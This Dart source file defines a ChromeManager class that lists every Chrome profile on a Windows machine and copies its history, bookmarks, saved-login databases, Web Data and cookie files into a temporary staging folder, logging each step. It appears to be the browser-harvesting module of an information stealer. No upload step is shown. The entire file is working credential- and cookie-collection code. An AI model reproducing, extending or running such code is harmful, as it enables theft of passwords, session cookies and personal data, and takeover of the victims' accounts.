import 'dart:io';

import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

class ChromeManager {
  static Directory get _directoryTemp => Directory(Enviroments.createTemp);
  static RegExp get _profileRegExp => RegExp(r'^(Default|Profile \d+)$');

  static Future<void> init() async {
    // HISTORY
    await _copyHistoryToTemp();

    // BOOKMARKS
    await _copyBookmarksToTemp();

    // LOGIN DATA FOR ACCOUNT
    await _copyLoginDataForAccountToTemp();

    // LOGIN DATA
    await _copyLoginDataToTemp();

    // WEB DATA
    await _copyWebDataToTemp();

    // COOKIES
    await _copyCookiesToTemp();
  }

  static Future<void> _copyHistoryToTemp() async {
    await _copyToTemp(fileName: 'History', extension: 'db');
    await LogManager.onLog('<Chrome> get history', statusError: 'INFO');
  }

  static Future<void> _copyBookmarksToTemp() async {
    await _copyToTemp(fileName: 'AccountBookmarks', extension: 'json');
    await LogManager.onLog('<Chrome> get bookmarks', statusError: 'INFO');
  }

  static Future<void> _copyLoginDataToTemp() async {
    await _copyToTemp(fileName: 'Login Data', extension: 'db');
    await LogManager.onLog('<Chrome> get LoginData', statusError: 'INFO');
  }

  static Future<void> _copyLoginDataForAccountToTemp() async {
    await _copyToTemp(fileName: 'Login Data For Account', extension: 'db');
    await LogManager.onLog(
      '<Chrome> get LoginDataForAccount',
      statusError: 'INFO',
    );
  }

  static Future<void> _copyWebDataToTemp() async {
    await _copyToTemp(fileName: 'Web Data', extension: 'db');
    await LogManager.onLog('<Chrome> get WebData', statusError: 'INFO');
  }

  static Future<void> _copyCookiesToTemp() async {
    for (final String profile in await _getProfilesChrome()) {
      try {
        final File file = File('$profile\\Network\\Cookies');

        if (!await file.exists()) continue;

        final Directory directoryChrome = Directory(
          '${_directoryTemp.path}\\chrome',
        );

        if (!await directoryChrome.exists()) {
          await directoryChrome.create();
        }

        final String name = file.path.split('\\').last;

        await file.copy('${directoryChrome.path}\\Cookies_$name.db');

        await LogManager.onLog('<Chrome> get cookies ', statusError: 'INFO');
      } catch (err) {
        await LogManager.onLog(err.toString());
      }
    }
  }

  static Future<void> _copyToTemp({
    required String fileName,
    required String extension,
  }) async {
    for (final String profile in await _getProfilesChrome()) {
      try {
        final File file = File('$profile\\$fileName');

        if (!await file.exists()) continue;

        final Directory directoryChrome = Directory(
          '${_directoryTemp.path}\\chrome',
        );

        if (!await directoryChrome.exists()) {
          await directoryChrome.create();
        }

        final String name = profile.split('\\').last;

        await file.copy(
          '${directoryChrome.path}\\${fileName}_$name.$extension',
        );
      } catch (err) {
        await LogManager.onLog(err.toString());
      }
    }
  }

  static Future<List<String>> _getProfilesChrome() async {
    final Directory userData = Directory(Enviroments.userDataDic);

    final List<String> profiles = [];

    for (final FileSystemEntity entity in userData.listSync()) {
      if (entity is! Directory) continue;

      final String name = entity.path.split('\\').last;

      if (_profileRegExp.hasMatch(name)) {
        profiles.add(entity.path);
      }
    }

    return [...profiles];
  }
}
